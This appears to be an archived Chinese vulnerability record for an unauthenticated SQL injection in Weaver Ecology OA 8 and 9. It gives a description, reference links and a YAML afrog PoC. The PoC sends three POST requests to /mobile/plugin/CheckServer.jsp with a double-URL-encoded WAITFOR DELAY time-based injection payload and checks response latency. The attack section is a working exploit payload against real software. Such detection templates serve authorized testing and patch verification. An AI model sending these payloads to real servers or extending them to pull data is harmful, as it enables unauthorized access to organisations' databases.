---
title: 'ecology-mobile-plugin-checkserver-sqli: 泛微 Ecology OA SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: ecology mobile plugin checkserver sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-mobile-plugin-checkserver-sqli.yaml
biupoc_url: https://poc.biu.life/ti/zQTr6Q18uX-qe8GQhcdX7_gbm4aWzuL0GwPn9MPDLQiEYBCMEOybRoBGKsZYm5dX6a7LLkLJzeqa1RjXSht398idnqepnCc-Iuhvl3G2OTegCzCoR--f2Vj8fJcxeA
references:
- https://stack.chaitin.com/vuldb/detail/45c33cdd-ced0-44b5-b067-1ae9e8dcee0f
- https://www.cnblogs.com/pursue-security/p/17677217.html
- https://blog.vackbot.com/archives/mou-oa-xi-tong-wei-shou-quan-sql-zhu-ru-lou-dong-fen-xi
- https://www.secrss.com/articles/54070
- https://stack.chaitin.com/techblog/detail/81
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%B3%9B%E5%BE%AEEcology%20OA%20%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8FSQL%E8%AF%AD%E5%8F%A5%E6%89%A7%E8%A1%8C.md
- https://download.sangfor.com.cn/d2da6043e3ae4a1bb69f0f5d8d2e73b0.pdf
- https://www.h3c.com/cn/d_202305/1844482_30003_0.htm
---

# ecology-mobile-plugin-checkserver-sqli: 泛微 Ecology OA SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zQTr6Q18uX-qe8GQhcdX7_gbm4aWzuL0GwPn9MPDLQiEYBCMEOybRoBGKsZYm5dX6a7LLkLJzeqa1RjXSht398idnqepnCc-Iuhvl3G2OTegCzCoR--f2Vj8fJcxeA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ecology mobile plugin checkserver sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微 Ecology OA 系统由于对用户传入的数据过滤处理不当，导致存在 SQL 注入漏洞，远程且未经过身份认证的攻击者可利用此漏洞进行 SQL 注入攻击，从而可窃取数据库敏感信息。长亭科技安全研究员经过分析后确认此漏洞同时影响 Ecology 9 和 8 两个版本系列，使用泛微 Ecology 的用户需尽快进行补丁更新升级。泛微 ecology 9.x 补丁版本号 <= v10.56泛微 ecology 8.x 补丁版本号 <= v10.56app="泛微-协同商务系统"app="泛微-协同办公OA"

## PoC

```yaml
id: ecology-mobile-plugin-checkserver-sqli

info:
  name: 泛微 Ecology OA SQL 注入漏洞
  author: chaitin
  severity: high
  verified: true
  description: |
    泛微 Ecology OA 系统由于对用户传入的数据过滤处理不当，导致存在 SQL 注入漏洞，远程且未经过身份认证的攻击者可利用此漏洞进行 SQL 注入攻击，从而可窃取数据库敏感信息。长亭科技安全研究员经过分析后确认此漏洞同时影响 Ecology 9 和 8 两个版本系列，使用泛微 Ecology 的用户需尽快进行补丁更新升级。
    泛微 ecology 9.x 补丁版本号 <= v10.56
    泛微 ecology 8.x 补丁版本号 <= v10.56
    app="泛微-协同商务系统"
    app="泛微-协同办公OA"
  reference:
    - https://stack.chaitin.com/techblog/detail?id=81
    - https://mp.weixin.qq.com/s/oO8EBzEb-9CheNPuSOJPnA
  tags: ecology,sqli
  created: 2024/08/30

set:
  randstr: randomInt(10000000, 50000000)
rules:
  r0:
    request:
      method: POST
      path: /mobile/plugin/CheckServer.jsp
      body: |
        timestamp=123&type=mobileSetting&settings=[{"scope":"2","module":"3","setting":"@%2527%2557%2541%2549%2554%2546%254f%2552%2520%2544%2545%254c%2541%2559%2527%2530%253a%2530%253a%2531%2530%2527%2573%2565%256c%2565%2563%2574%2520%2531%2520%2566%2572%256f%256d%2520%254d%256f%2562%2569%256c%2565%2544%256f%2563%2553%2565%2574%2574%2569%256e%2567%2520%2577%2568%2565%2572%2565%2527%2527%253d%2527|1","modulename":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F","include":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F","orasc":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F"}]
    expression: response.status == 200 && response.body.bcontains(b'"success":"1"') && response.latency <= 11000 &&  response.latency >= 10000 # sleep 10
  r1:
    request:
      method: POST
      path: /mobile/plugin/CheckServer.jsp
      body: |
        timestamp=123&type=mobileSetting&settings=[{"scope":"2","module":"3","setting":"@%2527%2557%2541%2549%2554%2546%254f%2552%2520%2544%2545%254c%2541%2559%2527%2530%253a%2530%253a%2536%2527%2573%2565%256c%2565%2563%2574%2520%2531%2520%2566%2572%256f%256d%2520%254d%256f%2562%2569%256c%2565%2544%256f%2563%2553%2565%2574%2574%2569%256e%2567%2520%2577%2568%2565%2572%2565%2527%2527%253d%2527|1","modulename":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F","include":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F","orasc":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F"}]
    expression: response.status == 200 && response.body.bcontains(b'"success":"1"') && response.latency <= 7000 &&  response.latency >= 6000 # sleep 6
  r2:
    request:
      method: POST
      path: /mobile/plugin/CheckServer.jsp
      body: |
        timestamp=123&type=mobileSetting&settings=[{"scope":"2","module":"3","setting":"@%2527%2557%2541%2549%2554%2546%254f%2552%2520%2544%2545%254c%2541%2559%2527%2530%253a%2530%253a%2531%2530%2527%2573%2565%256c%2565%2563%2574%2520%2531%2520%2566%2572%256f%256d%2520%254d%256f%2562%2569%256c%2565%2544%256f%2563%2553%2565%2574%2574%2569%256e%2567%2520%2577%2568%2565%2572%2565%2527%2527%253d%2527|1","modulename":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F","include":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F","orasc":"%E5%B1%B1%E6%B5%B7%E5%85%B3%E5%AE%89%E5%85%A8%E5%9B%A2%E9%98%9F"}]
    expression: response.status == 200 && response.body.bcontains(b'"success":"1"') && response.latency <= 11000 &&  response.latency >= 10000 # sleep 10
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_ecology-mobile-plugin-checkserver-sqli-泛微-ecology-oa-sql-注入漏洞.yaml`](../../pocs/2025/2025_ecology-mobile-plugin-checkserver-sqli-泛微-ecology-oa-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-mobile-plugin-checkserver-sqli.yaml
- https://stack.chaitin.com/vuldb/detail/45c33cdd-ced0-44b5-b067-1ae9e8dcee0f
- https://www.cnblogs.com/pursue-security/p/17677217.html
- https://blog.vackbot.com/archives/mou-oa-xi-tong-wei-shou-quan-sql-zhu-ru-lou-dong-fen-xi
- https://www.secrss.com/articles/54070
- https://stack.chaitin.com/techblog/detail/81
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%B3%9B%E5%BE%AEEcology%20OA%20%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8FSQL%E8%AF%AD%E5%8F%A5%E6%89%A7%E8%A1%8C.md
- https://download.sangfor.com.cn/d2da6043e3ae4a1bb69f0f5d8d2e73b0.pdf
- https://www.h3c.com/cn/d_202305/1844482_30003_0.htm
